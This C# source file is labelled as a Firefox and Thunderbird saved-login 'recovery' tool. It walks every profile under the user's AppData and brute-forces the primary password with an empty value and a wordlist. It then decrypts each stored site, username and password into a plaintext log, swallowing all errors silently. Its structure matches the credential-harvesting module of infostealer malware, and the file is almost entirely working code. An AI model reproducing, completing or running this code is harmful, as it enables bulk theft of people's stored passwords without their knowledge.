// Firefox / Thunderbird key4.db + logins.json recovery (empty or wordlist primary password).
using System;
using System.Collections.Generic;
using System.IO;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;

static class G {
    static byte[] Cat(byte[] a, byte[] b) {
        byte[] r = new byte[a.Length + b.Length];
        Buffer.BlockCopy(a, 0, r, 0, a.Length); Buffer.BlockCopy(b, 0, r, a.Length, b.Length); return r;
    }
    static byte[] Sha1(byte[] d) { using (SHA1 s = SHA1.Create()) return s.ComputeHash(d); }
    static byte[] K24(byte[] h) { byte[] k = new byte[24]; Buffer.BlockCopy(h, 0, k, 0, Math.Min(24, h.Length)); return k; }

    static byte[] Des3(byte[] k, byte[] iv, byte[] ct) {
        using (TripleDES t = TripleDES.Create()) {
            t.Mode = CipherMode.CBC; t.Padding = PaddingMode.None; t.Key = k; t.IV = iv;
            using (ICryptoTransform x = t.CreateDecryptor()) return x.TransformFinalBlock(ct, 0, ct.Length);
        }
    }
    static byte[] Aes(byte[] k, byte[] iv, byte[] ct) {
        using (Aes a = Aes.Create()) {
            a.Mode = CipherMode.CBC; a.Padding = PaddingMode.None; a.Key = k; a.IV = iv;
            using (ICryptoTransform x = a.CreateDecryptor()) return x.TransformFinalBlock(ct, 0, ct.Length);
        }
    }

    static int L(byte[] d, ref int p) {
        int l = d[p++];
        if (l < 0x80) return l;
        int n = l & 0x7f; l = 0;
        for (int i = 0; i < n; i++) l = (l << 8) | d[p++];
        return l;
    }

    static List<byte[]> Oct(byte[] d) {
        List<byte[]> r = new List<byte[]>();
        try {
            int p = 0;
            if (d[p++] != 0x30) return r;
            int end = p + L(d, ref p);
            while (p < end && p < d.Length) {
                if (d[p] == 0x30) { p++; L(d, ref p); continue; }
                if (d[p] == 0x06) { p++; int ol = L(d, ref p); p += ol; continue; }
                if (d[p] == 0x04) { p++; int ol = L(d, ref p); byte[] o = new byte[ol]; Buffer.BlockCopy(d, p, o, 0, ol); p += ol; r.Add(o); continue; }
                break;
            }
        } catch { }
        return r;
    }

    static byte[] TryKey(byte[] gs, byte[] chk, byte[] a11, string pw) {
        try {
            byte[] pwb = Encoding.UTF8.GetBytes(pw);
            byte[] hp = Sha1(Cat(gs, pwb));
            byte[] exp = Sha1(Cat(hp, pwb));
            List<byte[]> o = Oct(chk); if (o.Count < 2) return null;
            byte[] pt = Des3(K24(hp), o[0], o[1]);
            if (pt.Length < 20) return null;
            for (int i = 0; i < 20; i++) if (pt[i] != exp[i]) return null;
            List<byte[]> o2 = Oct(a11); if (o2.Count < 2) return null;
            List<byte[]> k = Oct(Des3(K24(hp), o2[0], o2[1]));
            return k.Count > 0 ? k[0] : null;
        } catch { return null; }
    }

    static string Dec(byte[] sdr, string b64) {
        try {
            List<byte[]> o = Oct(Convert.FromBase64String(b64)); if (o.Count < 2) return null;
            byte[] pt = sdr.Length == 24 ? Des3(sdr, o[0], o[1]) : Aes(sdr, o[0], o[1]);
            return Encoding.UTF8.GetString(pt).TrimEnd('\0');
        } catch { return null; }
    }

    static void Profile(string prof, string label, StringBuilder log) {
        string k4 = Path.Combine(prof, "key4.db"), lj = Path.Combine(prof, "logins.json");
        if (!File.Exists(k4) || !File.Exists(lj)) return;

        string tmp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N") + ".db");
        byte[] gs = null, chk = null, a11 = null;
        try {
            File.Copy(k4, tmp, true);
            using (System.Data.SQLite.SQLiteConnection c =
                new System.Data.SQLite.SQLiteConnection("Data Source=" + tmp + ";Read Only=True;")) {
                c.Open();
                using (System.Data.SQLite.SQLiteCommand q = new System.Data.SQLite.SQLiteCommand("SELECT item1,item2 FROM metadata WHERE id='password-check'", c))
                using (System.Data.SQLite.SQLiteDataReader r = q.ExecuteReader())
                    if (r.Read()) { gs = r[0] as byte[]; chk = r[1] as byte[]; }
                using (System.Data.SQLite.SQLiteCommand q = new System.Data.SQLite.SQLiteCommand("SELECT a11 FROM nssPrivate WHERE a11 IS NOT NULL", c))
                using (System.Data.SQLite.SQLiteDataReader r = q.ExecuteReader())
                    if (r.Read()) a11 = r[0] as byte[];
            }
        } catch { } finally { try { File.Delete(tmp); } catch { } }
        if (gs == null || chk == null || a11 == null) return;

        string txt;
        try { txt = File.ReadAllText(lj, Encoding.UTF8); } catch { return; }

        foreach (string pw in WC.Words()) {
            byte[] sdr = TryKey(gs, chk, a11, pw);
            if (sdr == null) continue;
            int n = 0;
            foreach (Match m in Regex.Matches(txt,
                "\"hostname\"\\s*:\\s*\"([^\"]*)\"[^}]*?\"encryptedUsername\"\\s*:\\s*\"([^\"]*)\"[^}]*?\"encryptedPassword\"\\s*:\\s*\"([^\"]*)\"",
                RegexOptions.Singleline)) {
                string u = Dec(sdr, m.Groups[2].Value), p = Dec(sdr, m.Groups[3].Value);
                if (u == null || p == null) continue;
                log.AppendLine("[" + label + ":" + Path.GetFileName(prof) + "] " + m.Groups[1].Value + "\t" + u + "\t" + p);
                n++;
            }
            log.AppendLine("[firefox] " + label + "/" + Path.GetFileName(prof) + " pw=" + (pw.Length == 0 ? "(none)" : pw) + " logins=" + n);
            return;
        }
        log.AppendLine("[firefox] " + label + "/" + Path.GetFileName(prof) + " master key NOT recovered");
    }

    public static void Run(StringBuilder log) {
        string app = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        foreach (string b in new string[] { "Mozilla\\Firefox", "Thunderbird" }) {
            string dir = Path.Combine(app, b, "Profiles");
            if (!Directory.Exists(dir)) continue;
            string[] profs;
            try { profs = Directory.GetDirectories(dir); } catch { continue; }
            foreach (string p in profs) { try { Profile(p, b, log); } catch { } }
        }
    }
}
